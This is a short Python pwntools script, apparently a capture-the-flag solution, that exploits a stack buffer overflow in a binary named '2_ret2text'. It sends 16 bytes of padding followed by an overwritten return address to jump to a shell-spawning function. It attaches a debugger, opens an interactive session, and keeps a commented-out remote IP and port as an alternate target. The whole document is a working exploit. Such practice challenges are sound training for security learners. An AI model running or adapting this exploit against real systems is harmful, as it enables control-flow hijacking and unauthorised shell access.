from pwn import *
context(arch='amd64', os='linux', log_level='debug')
#context.terminal=["tmux","splitw","-h"]
#r = remote('110.42.47.58', 33231)
r = process('2_ret2text')
#offset = 0x8 + 0x8
# shell_addr = 0x4011E2
# payload = b'a'*offset + p64(shell_addr)
payload = b'abcdefghijklmnop'+ b"\xE2\x11\x40\x00\x00"
gdb.attach(r)
time.sleep(1)

r.sendline(payload)
r.interactive()